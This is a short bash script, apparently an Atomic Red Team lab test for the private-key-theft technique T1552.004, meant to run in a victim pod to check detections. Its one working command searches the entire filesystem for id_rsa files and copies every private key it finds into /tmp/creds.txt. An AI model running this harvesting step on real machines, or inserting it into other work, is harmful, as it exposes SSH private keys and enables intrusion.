#!/bin/bash
# SPDX-License-Identifier: Apache-2.0
# Lab use only. Atomic Red Team T1552.004 test 2, in the victim pod.
# Exit 99: the technique did not take effect.
rm -f /tmp/creds.txt
find / -name "id_rsa" -type f -exec sh -c 'echo "=== $1 ===" >> /tmp/creds.txt; cat "$1" >> /tmp/creds.txt' _ {} \; 2>/dev/null
test -s /tmp/creds.txt || exit 99
